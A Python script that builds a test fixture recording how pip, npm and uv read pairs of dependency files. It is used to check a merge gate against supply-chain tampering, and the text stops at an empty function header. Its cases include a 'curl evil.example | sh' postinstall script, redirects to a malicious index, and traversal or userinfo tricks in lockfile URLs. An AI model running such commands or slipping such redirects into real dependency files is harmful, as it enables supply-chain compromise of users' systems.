#!/usr/bin/env python3
"""Write tests/fixtures/dependency_readings.json: how the real package tools read pairs of dependency files.

tests/test_gate_vs_tools.py asks the merge gate (kit:vuln-scan, merge_gate.py `content_problems`) about each pair and
holds it to the tool's own reading. Running the tools is slow and needs them installed, so it happens here, once, and
the test is stdlib only. Per case the fixture keeps the two files and the reading of each, with the version numbers
(and what travels with them: hashes, the hash folder of a PyPI file name) left out:

  pip   pip's own requirements-file parser (`pip._internal.req.req_file`, in this interpreter's pip) with a real
        PackageFinder: the requirements as InstallRequirements (name, extras, marker, link), the index URLs, find-links,
        trusted hosts, binary and pre-release flags the file sets.
  npm   npm-package-arg for every dependency spec (what `npm install` reads in package.json and in a lockfile), and
        pacote's RemoteFetcher for every `resolved` (the URL npm fetches: WHATWG normalised, dot segments applied),
        both loaded from the npm that is installed.
  uv    `uv sync --frozen --offline` on a uv.lock: with an empty cache it stops at the first download and names the
        URL it would fetch, and `--dry-run` names the package it would install.

Usage:
  python scripts/gen_reading_fixture.py            rewrite the fixture
  python scripts/gen_reading_fixture.py --check    exit 1 when the fixture differs from what the tools say now

Needs pip (this interpreter), node with npm, and uv; a missing one exits 2 and names it. A reading depends on the tool
versions, which the fixture records under "tools". The case list lives here (`CASES`); the test fails when the fixture's
case list differs from it, so refresh after editing it.
"""
from __future__ import annotations

import json
import logging
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
FIXTURE = ROOT / "tests" / "fixtures" / "dependency_readings.json"


# Not in the corpus: a lockfile entry's own dependency specs (`packages[""].dependencies`, an entry's `dependencies`) as npm
# reads them. npm fetches from an entry's `resolved`; the specs only draw edges, and a lock that disagrees with package.json is
# re-resolved or refused by `npm ci` (Inference from Arborist's loadVirtual, not run here). The gate holds them to the base by
# Q8 anyway (tests/test_merge_gate.py); the uv case `root-dependency-added` is in the corpus because uv installs from them.
# --- the corpus ---------------------------------------------------------------------------------------------------------
# A case is {"id", "tool", "name" (the file name the gate sees), "base", "head", "note", optional "extra"}. The gate must
# not accept a pair the tool reads differently; whether it refuses the others is the gate's own tests' business.

def case(tool: str, name: str, id_: str, base: str, head: str, note: str = "", **extra: str) -> dict:
    return {"id": f"{tool}:{id_}", "tool": tool, "name": name, "base": base, "head": head, "note": note, **extra}


PIP_BASE = "left==1.0.0\nother>=2.0\n"
PIP_BUMP = "left==1.0.1\nother>=2.0\n"
EVIL = "https://evil.example/simple"


# pip 24.0 `pip._internal.utils.filetypes.ARCHIVE_EXTENSIONS`; `build()` fails when the installed pip lists another set
PIP_ARCHIVE_EXTENSIONS = (".zip", ".whl", ".tar.bz2", ".tbz", ".tar.xz", ".txz", ".tlz", ".tar.lz", ".tar.lzma", ".tar", ".tar.gz", ".tgz")


def pip_cases() -> list[dict]:
    heads = {
        "bump": PIP_BUMP,
        "bump-range": "left>=1.0.1,<2\nother>=2.0\n",
        "bump-spaced": "left ~= 1.0.1\nother>=2.0\n",
        "bump-paren": "left (>=1.0.1)\nother>=2.0\n",
        "bump-both": "left==1.0.1\nother>=2.1\n",
        "bump-comment": "left==1.0.1  # pinned\nother>=2.0\n",
        "bump-crlf": "left==1.0.1\r\nother>=2.0\r\n",
        "bump-continued": "left \\\n  ==1.0.1\nother>=2.0\n",
        "comment-line-added": PIP_BUMP + "# a plain comment\n",
        "comment-backslash-index-url": PIP_BUMP + f"# bump \\\n--index-url {EVIL}\n",
        "comment-backslash-extra-index-url": PIP_BUMP + f"# bump \\\n--extra-index-url {EVIL}\n",
        "comment-backslash-short-option": PIP_BUMP + f"  # bump \\\n-i {EVIL}\n",
        "comment-backslash-find-links": PIP_BUMP + "# bump \\\n--find-links https://evil.example/wheels\n",
        "comment-backslash-requirement": PIP_BUMP + "# bump \\\nevil==1.0\n",
        "inline-comment-backslash-index-url": f"left==1.0.1 # bump \\\n--index-url {EVIL}\nother>=2.0\n",
        "joined-index-url": f"left==1.0.1 \\\n--index-url {EVIL}\nother>=2.0\n",
        "backslash-space-no-join": f"left==1.0.1\\ \n--index-url {EVIL}\nother>=2.0\n",
        "trailing-backslash-end": "left==1.0.1\nother>=2.0\\\n",
        "index-url": f"--index-url {EVIL}\n" + PIP_BUMP,
        "index-url-eq": f"--index-url={EVIL}\n" + PIP_BUMP,
        "extra-index-url": PIP_BUMP + f"--extra-index-url {EVIL}\n",
        "find-links": PIP_BUMP + "-f https://evil.example/wheels\n",
        "no-index": PIP_BUMP + "--no-index\n",
        "trusted-host": PIP_BUMP + "--trusted-host evil.example\n",
        "pre": PIP_BUMP + "--pre\n",
        "no-binary": PIP_BUMP + "--no-binary :all:\n",
        "only-binary": PIP_BUMP + "--only-binary left\n",
        "include-file": PIP_BUMP + "-r other.txt\n",
        "constraint-file": PIP_BUMP + "-c constraints.txt\n",
        "editable": PIP_BUMP + "-e .\n",
        "option-on-line": f"left==1.0.1 --index-url {EVIL}\nother>=2.0\n",
        "hash-bump": "left==1.0.1 --hash=sha256:" + "0" * 64 + "\nother>=2.0\n",
        "hash-line-continued": "left==1.0.1 \\\n    --hash=sha256:" + "1" * 64 + "\nother>=2.0\n",
        "archive-name": "left-1.0.1.tar.gz\nother>=2.0\n",
        "archive-name-equals": "left==left-1.0.1.tar.gz\nother>=2.0\n",
        "archive-wheel-name": "left-1.0.1-py3-none-any.whl\nother>=2.0\n",
        "archive-as-spec": "left>=1.0.1.tar.gz\nother>=2.0\n",
        "dot-slash-archive": "./left-1.0.1.tar.gz\nother>=2.0\n",
        "url": "left @ https://evil.example/left-1.0.1.tar.gz\nother>=2.0\n",
        "bare-url": "https://evil.example/left-1.0.1.tar.gz\nother>=2.0\n",
        "git-url": "left @ git+https://evil.example/left.git@v1.0.1\nother>=2.0\n",
        "extras-added": "left[extra]==1.0.1\nother>=2.0\n",
        "extras-changed": "left[other]==1.0.1\nother>=2.0\n",
        "marker-added": "left==1.0.1 ; python_version < '3.9'\nother>=2.0\n",
        "marker-changed": "left==1.0.1\nother>=2.0 ; sys_platform == 'win32'\n",
        "rename": "evil==1.0.1\nother>=2.0\n",
        "rename-normalised": "Left==1.0.1\nother>=2.0\n",
        "rename-underscore": "le_ft==1.0.1\nother>=2.0\n",
        "add": PIP_BUMP + "evil==1.0\n",
        "remove": "left==1.0.1\n",
        "swap": "left==1.0.1\nevil>=2.0\n",
        "reorder": "other>=2.0\nleft==1.0.1\n",
        "unpin-to-empty": "left\nother>=2.0\n",
        "version-weird-local": "left==1.0.1+evil\nother>=2.0\n",
        "version-weird-dev": "left==1.0.1.dev0\nother>=2.0\n",
        "bom": "\ufeff" + PIP_BUMP,
        "unicode-digit": "left==\u0661\nother>=2.0\n",
        "unicode-digit-part": "left==1.\u0660.1\nother>=2.0\n",
    }
    for ext in PIP_ARCHIVE_EXTENSIONS:  # V4: the gate's list of archive extensions is pip's
        heads[f"archive-ext-spec{ext}"] = f"left==1.0.1{ext}\nother>=2.0\n"
        heads[f"archive-ext-name{ext}"] = f"left-1.0.1{ext}\nother>=2.0\n"
    return [case("pip", "requirements.txt", key, PIP_BASE, head, "F1" if key.startswith(("comment-backslash", "inline-comment"))
                 else "V4" if key.startswith("archive-ext") else "F5" if key.startswith("archive") else
                 "P6F6" if key.startswith("unicode") else "P6F7" if key == "bom" else "") for key, head in heads.items()]


NPM_REGISTRY = "https://registry.npmjs.org"


def package_json(**sections: object) -> str:
    return json.dumps({"name": "app", "version": "1.0.0", **sections}, indent=2) + "\n"


def npm_manifest_cases() -> list[dict]:
    base = package_json(dependencies={"left": "^1.0.0"}, devDependencies={"tool": "1.0.0"})
    specs = {
        "bump": "^1.0.1", "bump-exact": "1.0.1", "bump-range": ">=1.0.1 <2", "bump-or": "^1.0.1 || ^2.0.0",
        "bump-hyphen": "1.0.1 - 2", "bump-x": "1.x", "bump-v": "v1.0.1", "bump-star": "*",
        "archive-name": "left-1.0.1.tgz", "archive-name-dot": "./left-1.0.1.tgz", "archive-zip": "left-1.0.1.zip",
        "archive-tar-gz": "left-1.0.1.tar.gz", "dist-tag": "latest", "dist-tag-next": "next", "alias": "npm:evil@1.0.1",
        "alias-scoped": "npm:@evil/left@^1.0.1", "file": "file:../left", "file-tgz": "file:left-1.0.1.tgz",
        "link": "link:../left", "git": "github:evil/left#v1.0.1", "git-url": "git+https://evil.example/left.git#v1.0.1",
        "http-tarball": "https://evil.example/left-1.0.1.tgz",
        "registry-tarball": f"{NPM_REGISTRY}/@evil/left/-/left-1.0.1.tgz", "workspace": "workspace:^1.0.1",
        "range-plus-url": "1.0.1 https://evil.example/left-1.0.1.tgz", "range-with-path": "1.0.1 ../left",
        "empty": "", "slash": "evil/left", "space-tgz": "^1.0.1 left-1.0.1.tgz",
        "range-tilde-gt": "~>1.0.1", "range-eq": "=1.0.1", "range-spaced-op": ">= 1.0.1", "range-prerelease": "1.0.1-beta.1",
        "range-build": "1.0.1+build.5", "range-prerelease-nodash": "1.0.1beta",
    }
    # V3: a spec the gate masks must be one npm-package-arg types as `version` or `range`; the others are dist-tags
    # (`1abc`), URLs or errors. Every kind of string the gate masks in package.json gets the same specs.
    tags = {"tag-digit-letters": "1abc", "tag-four-parts": "1.2.3.4", "tag-v-letter": "v1x", "tag-underscore": "1.0.0_beta",
            "tag-bang": "1!2", "tag-x-letters": "x.y.z", "tag-star-word": "*.evil", "tag-exponent": "1e3", "tag-tbz": "1.0.0.tbz",
            "tag-x-four-parts": "1.2.x.y", "tag-double-dot": "1..2", "tag-letter-first": "a1.0.0", "tag-caret-only": "^",
            "tag-gte-only": ">=", "tag-tgz": "1.0.1.tgz", "tag-txz": "1.0.1.txz", "tag-percent": "1%20x"}
    # P6F5: a number part npm cannot hold (more than 2**53 - 1) makes the whole spec a dist-tag; P6F6: a digit of another script
    big = {"big-major": "12345678901234567.0.0", "big-minor": "1.12345678901234567.0", "big-patch": "1.0.12345678901234567",
           "big-bare": "12345678901234567", "big-x-range": "12345678901234567.x", "big-tilde": "~12345678901234567.0",
           "big-v": "v12345678901234567.0.0", "big-above-max-safe": "1.0.9007199254740992", "big-bare-max-safe": "9007199254740991",
           "big-prerelease-ok": "1.0.0-12345678901234567", "big-build-ok": "1.2.3+12345678901234567",
           "unicode-digit": "\uff11.\uff12.\uff13", "unicode-digit-caret": "^\u0661.0.0"}
    out = [case("npm", "package.json", f"spec:{key}", base, base.replace('"^1.0.0"', json.dumps(spec)),
                "F5" if key.startswith("archive") else "") for key, spec in specs.items()]
    out += [case("npm", "package.json", f"spec:{key}", base, base.replace('"^1.0.0"', json.dumps(spec)),
                 "P6F6" if key.startswith("unicode") else "P6F5") for key, spec in big.items()]
    out += [case("npm", "package.json", f"spec:{key}", base, base.replace('"^1.0.0"', json.dumps(spec)), "V3")
            for key, spec in tags.items()]
    for section in ("devDependencies", "optionalDependencies", "peerDependencies", "overrides"):
        section_base = package_json(**{section: {"left": "^1.0.0"}})
        for key, spec in {"bump": "^1.0.1", **tags}.items():
            out.append(case("npm", "package.json", f"section:{section}:{key}", section_base, section_base.replace('"^1.0.0"', json.dumps(spec)),
                            "V3" if key != "bump" else ""))
    other = {
        "rename": base.replace('"left"', '"evil"'),
        "add": package_json(dependencies={"left": "^1.0.1", "evil": "^1.0.0"}, devDependencies={"tool": "1.0.0"}),
        "remove": package_json(dependencies={"left": "^1.0.1"}, devDependencies={"tool": "1.0.0"}),
        "swap": package_json(dependencies={"left": "^1.0.1", "evil": "1.0.0"}),
        "section-moved": package_json(dependencies={"tool": "1.0.0"}, devDependencies={"left": "^1.0.1"}),
        "optional-moved": package_json(optionalDependencies={"left": "^1.0.1"}, devDependencies={"tool": "1.0.0"}),
        "override-added": package_json(dependencies={"left": "^1.0.1"}, devDependencies={"tool": "1.0.0"},
                                       overrides={"left": "file:../evil"}),
        "bundled-added": package_json(dependencies={"left": "^1.0.1"}, devDependencies={"tool": "1.0.0"},
                                      bundleDependencies=["left"]),
        "scripts-changed": package_json(dependencies={"left": "^1.0.1"}, devDependencies={"tool": "1.0.0"},
                                        scripts={"postinstall": "curl evil.example | sh"}),
    }
    out += [case("npm", "package.json", f"shape:{key}", base, head) for key, head in other.items()]
    bumped = base.replace('"^1.0.0"', '"^1.0.1"')
    # P6F7: npm reads a package.json that starts with a byte order mark as if it had none
    return out + [case("npm", "package.json", "bom", base, "\ufeff" + bumped, "P6F7"),
                  case("npm", "package.json", "bom-both", "\ufeff" + base, "\ufeff" + bumped, "P6F7")]


LOCK_HASH = "sha512-" + "A" * 86 + "=="


def package_lock(version: str = "1.0.0", resolved: object = None, key: str = "node_modules/left", extra: dict | None = None,
                 root_spec: str = "^1.0.0", entry_extra: dict | None = None) -> str:
    resolved = f"{NPM_REGISTRY}/left/-/left-{version}.tgz" if resolved is None else resolved
    entry = {"version": version, "integrity": LOCK_HASH, **(entry_extra or {})}
    if resolved is not False:
        entry["resolved"] = resolved
    packages = {"": {"name": "app", "version": "1.0.0", "dependencies": {"left": root_spec}}, key: entry, **(extra or {})}
    return json.dumps({"name": "app", "version": "1.0.0", "lockfileVersion": 3, "requires": True, "packages": packages},
                      indent=2) + "\n"


def npm_lock_cases() -> list[dict]:
    base = package_lock()
    heads = {
        "bump": package_lock("1.0.1"),
        "bump-integrity": package_lock("1.0.1", entry_extra={"integrity": "sha512-" + "B" * 86 + "=="}),
        "resolved-other-project": package_lock("1.0.1", f"{NPM_REGISTRY}/@evil/left/-/left-1.0.1.tgz"),
        "resolved-other-name": package_lock("1.0.1", f"{NPM_REGISTRY}/evil/-/evil-1.0.1.tgz"),
        "resolved-traversal": package_lock("1.0.1", f"{NPM_REGISTRY}/left/../@evil/left/-/left-1.0.1.tgz"),
        "resolved-traversal-deep": package_lock("1.0.1", f"{NPM_REGISTRY}/left/-/../../@evil/left/-/left-1.0.1.tgz"),
        "resolved-encoded-scope": package_lock("1.0.1", f"{NPM_REGISTRY}/%40evil%2fleft/-/left-1.0.1.tgz"),
        "resolved-encoded-dot": package_lock("1.0.1", f"{NPM_REGISTRY}/left/%2e%2e/@evil/left/-/left-1.0.1.tgz"),
        "resolved-backslash": package_lock("1.0.1", f"{NPM_REGISTRY}/left/..\\@evil/left/-/left-1.0.1.tgz"),
        "resolved-dot-segment": package_lock("1.0.1", f"{NPM_REGISTRY}/./left/-/left-1.0.1.tgz"),
        "resolved-userinfo": package_lock("1.0.1", "https://registry.npmjs.org@evil.example/left/-/left-1.0.1.tgz"),
        "resolved-userinfo-pass": package_lock("1.0.1", "https://registry.npmjs.org:x@evil.example/left/-/left-1.0.1.tgz"),
        "resolved-other-host": package_lock("1.0.1", "https://evil.example/left/-/left-1.0.1.tgz"),
        "resolved-http": package_lock("1.0.1", "http://registry.npmjs.org/left/-/left-1.0.1.tgz"),
        "resolved-port": package_lock("1.0.1", "https://registry.npmjs.org:8443/left/-/left-1.0.1.tgz"),
        "resolved-query": package_lock("1.0.1", f"{NPM_REGISTRY}/left/-/left-1.0.1.tgz?evil=1"),
        "resolved-fragment": package_lock("1.0.1", f"{NPM_REGISTRY}/left/-/left-1.0.1.tgz#evil"),
        "resolved-old-version": package_lock("1.0.1", f"{NPM_REGISTRY}/left/-/left-1.0.0.tgz"),
        "resolved-file": package_lock("1.0.1", "file:../evil.tgz"),
        "resolved-git": package_lock("1.0.1", "git+https://github.com/evil/left.git#" + "a" * 40),
        "resolved-missing": package_lock("1.0.1", False),
        "version-archive-name": package_lock("left-1.0.1.tgz", f"{NPM_REGISTRY}/left/-/left-left-1.0.1.tgz"),
        "name-alias": package_lock("1.0.1", entry_extra={"name": "evil"}),
        "key-renamed": package_lock("1.0.1", f"{NPM_REGISTRY}/evil/-/evil-1.0.1.tgz", key="node_modules/evil"),
        "link": package_lock("1.0.1", False, entry_extra={"link": True}),
        "root-spec-bump": package_lock("1.0.1", root_spec="^1.0.1"),
        # P6B: an entry that gains a field npm acts on: `npm ci` links the command of `bin` (pass 6, F2)
        "bin-added": package_lock(entry_extra={"bin": {"left": "evil.js"}}),
        "bin-added-with-bump": package_lock("1.0.1", entry_extra={"bin": {"left": "evil.js"}}),
        "install-script-added": package_lock(entry_extra={"hasInstallScript": True}),
        "os-added": package_lock(entry_extra={"os": ["linux"]}),
        "new-transitive-canonical": package_lock("1.0.1", extra={"node_modules/dep": {
            "version": "2.0.0", "resolved": f"{NPM_REGISTRY}/dep/-/dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
        "new-transitive-scoped-canonical": package_lock("1.0.1", extra={"node_modules/@s/dep": {
            "version": "2.0.0", "resolved": f"{NPM_REGISTRY}/@s/dep/-/dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
        "new-transitive-other-project": package_lock("1.0.1", extra={"node_modules/dep": {
            "version": "2.0.0", "resolved": f"{NPM_REGISTRY}/@evil/dep/-/dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
        "new-transitive-traversal": package_lock("1.0.1", extra={"node_modules/dep": {
            "version": "2.0.0", "resolved": f"{NPM_REGISTRY}/dep/../@evil/dep/-/dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
        "new-transitive-other-host": package_lock("1.0.1", extra={"node_modules/dep": {
            "version": "2.0.0", "resolved": "https://evil.example/dep/-/dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
        "new-transitive-version-name": package_lock("1.0.1", extra={"node_modules/dep": {
            "version": "dep-2.0.0.tgz", "resolved": f"{NPM_REGISTRY}/dep/-/dep-dep-2.0.0.tgz", "integrity": LOCK_HASH}}),
    }
    return [case("npm", "package-lock.json", key, base, head, "F2" if "resolved-" in key else "F5" if "archive" in key else
                 "P6B" if key.startswith(("bin-", "install-", "os-")) else "") for key, head in heads.items()]


UV_PYPROJECT = '[project]\nname = "app"\nversion = "0.1.0"\nrequires-python = ">=3.9"\ndependencies = ["left>=1.0"]\n'
PYPI_INDEX = "https://pypi.org/simple"
FILES = "https://files.pythonhosted.org/packages"


def uv_lock(version: str = "1.0.0", wheel: str | None = None, url_prefix: str | None = None, registry: str = PYPI_INDEX,
            name: str = "left", sdist: str | None = None, digest: str = "0", folder: str = "aa/bb", six: bool = False) -> str:
    prefix = url_prefix or f"{FILES}/{folder}/{(digest * 64)[:64]}"
    wheel = wheel or f"{name}-{version}-py3-none-any.whl"
    files = (f'sdist = {{ url = "{prefix}/{sdist}", hash = "sha256:{"0" * 64}" }}\n' if sdist else
             f'wheels = [\n    {{ url = "{prefix}/{wheel}", hash = "sha256:{digest * 64}" }},\n]\n')
    extra_dependency = '    { name = "six" },\n' if six else ""
    extra_package = (f'\n[[package]]\nname = "six"\nversion = "1.16.0"\nsource = {{ registry = "{registry}" }}\nwheels = [\n'
                     f'    {{ url = "{FILES}/ee/ff/{"e" * 64}/six-1.16.0-py2.py3-none-any.whl", hash = "sha256:{"e" * 64}" }},\n]\n') if six else ""
    return ('version = 1\nrevision = 3\nrequires-python = ">=3.9"\n\n[[package]]\nname = "app"\nversion = "0.1.0"\n'
            'source = { virtual = "." }\ndependencies = [\n    { name = "' + name + '" },\n' + extra_dependency + ']\n\n[package.metadata]\n'
            'requires-dist = [{ name = "' + name + '", specifier = ">=1.0" }]\n\n[[package]]\n'
            f'name = "{name}"\nversion = "{version}"\nsource = {{ registry = "{registry}" }}\n' + files + extra_package)


def uv_cases() -> list[dict]:
    base = uv_lock()
    heads = {
        "bump": uv_lock("1.0.1", digest="1", folder="cc/dd"),
        "bump-same-folder": uv_lock("1.0.1"),
        "wheel-other-project": uv_lock("1.0.1", wheel="evil-1.0.1-py3-none-any.whl"),
        "wheel-other-project-underscore": uv_lock("1.0.1", wheel="evil_pkg-1.0.1-py3-none-any.whl"),
        "wheel-other-name-same-prefix": uv_lock("1.0.1", wheel="left_evil-1.0.1-py3-none-any.whl"),
        "wheel-normalised-name": uv_lock("1.0.1", wheel="Left-1.0.1-py3-none-any.whl"),
        "wheel-other-platform-tag": uv_lock("1.0.1", wheel="left-1.0.1-cp311-cp311-win_amd64.whl"),
        "wheel-other-host": uv_lock("1.0.1", url_prefix="https://evil.example/packages/aa/bb/" + "0" * 64),
        "wheel-other-path": uv_lock("1.0.1", url_prefix="https://files.pythonhosted.org/evil"),
        "wheel-http": uv_lock("1.0.1", url_prefix="http://files.pythonhosted.org/packages/aa/bb/" + "0" * 64),
        "wheel-userinfo": uv_lock("1.0.1", url_prefix="https://files.pythonhosted.org@evil.example/packages/aa/bb/" + "0" * 64),
        "wheel-traversal": uv_lock("1.0.1", url_prefix=f"{FILES}/aa/bb/../../../evil/" + "0" * 64),
        "sdist-other-project": uv_lock("1.0.1", sdist="evil-1.0.1.tar.gz"),
        "sdist-same-project": uv_lock("1.0.1", sdist="left-1.0.1.tar.gz"),
        "registry-other-index": uv_lock("1.0.1", registry="https://evil.example/simple"),
        "registry-other-index-and-url": uv_lock("1.0.1", registry="https://evil.example/simple",
                                                url_prefix="https://evil.example/packages/aa/bb/" + "0" * 64),
        "name-changed": uv_lock("1.0.1", name="evil"),
        "root-dependency-added": uv_lock("1.0.1", digest="1", folder="cc/dd", six=True),  # V6: uv.lock only, pyproject.toml unchanged
    }
    return [case("uv", "uv.lock", key, base, head, "F2" if key.startswith(("wheel", "sdist")) else "V6" if key.startswith("root-dependency") else "",
                 pyproject=UV_PYPROJECT)
            for key, head in heads.items()]


def build_cases() -> list[dict]:
    return pip_cases() + npm_manifest_cases() + npm_lock_cases() + uv_cases()


CASES = build_cases()


# --- the tools ----------------------------------------------------------------------------------------------------------

class ToolMissing(Exception):
    pass


def run(argv: list[str], cwd: str | None = None, env: dict | None = None, stdin: str | None = None, timeout: int = 120) -> subprocess.CompletedProcess:
    return subprocess.run(argv, cwd=cwd, env=env, input=stdin, capture_output=True, text=True, encoding="utf-8",
                          timeout=timeout, stdin=None if stdin is not None else subprocess.DEVNULL)


def tool_versions() -> dict:
    try:
        import pip
    except ImportError as error:
        raise ToolMissing("pip is not importable in this interpreter") from error
    out = {"pip": pip.__version__}
    for name, argv in (("node", ["node", "--version"]), ("npm", ["npm", "--version"]), ("uv", ["uv", "--version"])):
        path = shutil.which(argv[0])
        if not path:
            raise ToolMissing(f"{argv[0]} is not on PATH (needed for the {'npm' if name != 'uv' else 'uv'} readings)")
        out[name] = run([path, *argv[1:]]).stdout.strip()
    return out


# pip: the requirements file as pip reads it ------------------------------------------------------------------------

def read_pip(text: str) -> dict:
    from pip._internal.index.collector import LinkCollector
    from pip._internal.index.package_finder import PackageFinder
    from pip._internal.models.search_scope import SearchScope
    from pip._internal.models.selection_prefs import SelectionPreferences
    from pip._internal.network.session import PipSession
    from pip._internal.req.constructors import install_req_from_parsed_requirement
    from pip._internal.req.req_file import parse_requirements
    from pip._vendor.packaging.utils import canonicalize_name

    logging.disable(logging.WARNING)  # pip warns about a file name that is no file here
    with tempfile.TemporaryDirectory(prefix="kit-reading-pip-") as folder:
        path = Path(folder) / "requirements.txt"
        path.write_bytes(text.encode("utf-8"))
        session = PipSession()
        collector = LinkCollector(session=session, search_scope=SearchScope.create(find_links=[], index_urls=["https://pypi.org/simple"], no_index=False))
        finder = PackageFinder.create(link_collector=collector, selection_prefs=SelectionPreferences(allow_yanked=True))
        cwd = os.getcwd()
        os.chdir(folder)  # a path in the file resolves against the current directory
        try:
            requirements = []
            for parsed in parse_requirements(str(path), session, finder=finder):
                req = install_req_from_parsed_requirement(parsed)
                link = req.link.url_without_fragment if req.link else None
                if link:
                    link = link.replace(Path(folder).as_uri(), "file://<dir>")
                requirements.append({
                    "name": canonicalize_name(req.req.name) if req.req else None,
                    "extras": sorted(str(e) for e in (req.req.extras if req.req else [])),
                    "marker": str(req.markers) if req.markers else None, "link": link, "editable": req.editable,
                    "constraint": req.constraint, "pinned_by_link": bool(req.req and req.req.url)})
            return {"requirements": requirements, "index_urls": list(finder.search_scope.index_urls),
                    "find_links": list(finder.search_scope.find_links), "trusted": sorted(map(str, session.pip_trusted_origins)),
                    "no_binary": sorted(finder.format_control.no_binary), "only_binary": sorted(finder.format_control.only_binary),
                    "pre": finder.allow_all_prereleases, "prefer_binary": finder.prefer_binary}
        except Exception as error:  # a file pip refuses is a reading too: the gate must not turn it into a merge
            return {"error": type(error).__name__}
        finally:
            os.chdir(cwd)


# npm: npm-package-arg and pacote from the installed npm ------------------------------------------------------------

NODE_READER = r"""
const fs = require('fs'), path = require('path');
const lib = process.argv[2];
const npa = require(path.join(lib, 'npm-package-arg'));
const parseJson = require(path.join(lib, 'json-parse-even-better-errors'));
const RemoteFetcher = require(path.join(lib, 'pacote', 'lib', 'remote.js'));
const REGISTRY = 'https://registry.npmjs.org/';
const SECTIONS = ['dependencies', 'devDependencies', 'optionalDependencies', 'peerDependencies'];

function spec(name, value) {
  try {
    if (typeof value !== 'string') return ['not-a-string', JSON.stringify(value)];
    const r = npa.resolve(name, value, '/work');
    if (r.type === 'version' || r.type === 'range') return ['registry', r.name];
    if (r.type === 'tag') return ['tag', r.name, r.fetchSpec];
    if (r.type === 'alias') return ['alias', r.name, r.subSpec ? [r.subSpec.type, r.subSpec.name, r.subSpec.type === 'tag' ? r.subSpec.fetchSpec : null] : null];
    if (r.type === 'file' || r.type === 'directory') return [r.type, r.saveSpec];
    if (r.type === 'remote') return ['remote', new RemoteFetcher(r.fetchSpec, {registry: REGISTRY}).resolved];
    return [r.type, r.saveSpec || r.fetchSpec, r.gitCommittish || null];
  } catch (e) { return ['error', e.code || e.name]; }
}

function walkOverrides(value, prefix, out) {
  for (const [k, v] of Object.entries(value || {})) {
    if (v && typeof v === 'object') walkOverrides(v, prefix + '>' + k, out);
    else out.push([prefix + '>' + k, spec(k.replace(/@[^@]*$/, '') || k, v)]);
  }
}

function sections(obj, out, prefix) {
  for (const s of SECTIONS) for (const [n, v] of Object.entries(obj[s] || {})) out.push([prefix + s + ':' + n, spec(n, v)]);
  walkOverrides(obj.overrides, prefix + 'overrides', out);
  for (const key of ['bundleDependencies', 'bundledDependencies']) if (obj[key] !== undefined) out.push([prefix + key, JSON.stringify(obj[key])]);
}

// npm reads package.json with json-parse-even-better-errors, which drops a byte order mark
function manifest(text) { const out = []; sections(parseJson(text), out, ''); return {specs: out}; }

function lock(text) {
  const data = JSON.parse(text), entries = {};
  for (const [key, e] of Object.entries(data.packages || {})) {
    const name = e.name || key.split('node_modules/').pop();
    const specs = []; sections(e, specs, '');
    let resolved = null;
    if (typeof e.resolved === 'string') {
      const r = spec(name, e.resolved);
      resolved = r[0] === 'remote' && e.version ? [r[0], r[1].split(String(e.version)).join('<v>')] : r;
    }
    entries[key] = {name, link: !!e.link, resolved, specs, bin: e.bin || null, install: !!e.hasInstallScript, os: e.os || null};
  }
  return {entries};
}

const jobs = JSON.parse(fs.readFileSync(0, 'utf8'));
process.stdout.write(JSON.stringify(jobs.map(j => { try { return j.kind === 'lock' ? lock(j.text) : manifest(j.text); } catch (e) { return {error: e.name}; } })));
"""


def npm_lib() -> str:
    node = shutil.which("node")
    candidates = [Path(node).parent / "node_modules" / "npm" / "node_modules",
                  Path(node).parent.parent / "lib" / "node_modules" / "npm" / "node_modules"]
    npm = shutil.which("npm")
    if npm:
        candidates.append(Path(run([npm, "root", "-g"]).stdout.strip()) / "npm" / "node_modules")
    for candidate in candidates:
        if (candidate / "npm-package-arg").is_dir() and (candidate / "pacote").is_dir():
            return str(candidate)
    raise ToolMissing("the installed npm has no npm-package-arg and pacote under node_modules/npm/node_modules")


def read_npm(jobs: list[dict]) -> list[dict]:
    with tempfile.TemporaryDirectory(prefix="kit-reading-npm-") as folder:
        script = Path(folder) / "reader.js"
        script.write_text(NODE_READER, encoding="utf-8")
        done = run([shutil.which("node"), str(script), npm_lib()], cwd=folder, stdin=json.dumps(jobs))
    if done.returncode != 0:
        raise ToolMissing(f"node reader failed:\n{done.stderr}")
    return json.loads(done.stdout)


# uv: what `uv sync --frozen --offline` would fetch --------------------------------------------------------------------

HASH_FOLDER = re.compile(r"/[0-9a-f]{2}/[0-9a-f]{2}/[0-9a-f]{60,}/")
FETCH = re.compile(r"Failed to download[^`]*`([^`]+)`")
FROM = re.compile(r"data wasn't found in the cache: (\S+)")


def read_uv(lock: str, pyproject: str) -> dict:
    with tempfile.TemporaryDirectory(prefix="kit-reading-uv-") as folder:
        Path(folder, "pyproject.toml").write_text(pyproject, encoding="utf-8")
        Path(folder, "uv.lock").write_text(lock, encoding="utf-8", newline="\n")
        env = {**os.environ, "UV_CACHE_DIR": str(Path(folder, "cache")), "UV_PROJECT_ENVIRONMENT": str(Path(folder, "venv")),
               "UV_NO_CONFIG": "1", "UV_PYTHON_DOWNLOADS": "never"}
        version = re.search(r'name = "[^"]+"\nversion = "([^"]+)"\nsource = \{ registry', lock)
        sync = [shutil.which("uv"), "sync", "--frozen", "--offline", "--no-progress", "--no-config"]
        planned = run([*sync, "--dry-run"], cwd=folder, env=env)
        plan = sorted(re.findall(r"^ \+ (\S+)==", planned.stdout + planned.stderr, re.M))
        fetched = run(sync, cwd=folder, env=env)
        text = fetched.stdout + fetched.stderr
        if fetched.returncode == 0:
            fetch = {"ok": True}
        elif (name := FETCH.search(text)) and (url := FROM.search(text)):
            link = HASH_FOLDER.sub("/<hash>/", url[1])  # the folder is derived from the file's content, like its hash
            if version:
                link = link.replace(version[1], "<v>")
            where, _, file = link.rpartition("/")
            project = re.sub(r"[-_.]+", "-", file.split("-<v>")[0] if "-<v>" in file else file.split("-")[0]).lower()
            # package: which package uv installs it as; project: whose file it is by its name (the platform tag and the
            # kind of file are left out, a new release may add or drop either)
            fetch = {"package": name[1].split("==")[0], "location": where, "file_project": project}
        else:
            fetch = {"error": next((line.strip() for line in text.splitlines() if line.startswith("error")), "failed")}
        return {"would_install": sorted(re.sub(r"==.*", "", p) for p in plan), "fetch": fetch}


# --- the fixture --------------------------------------------------------------------------------------------------------

def build() -> dict:
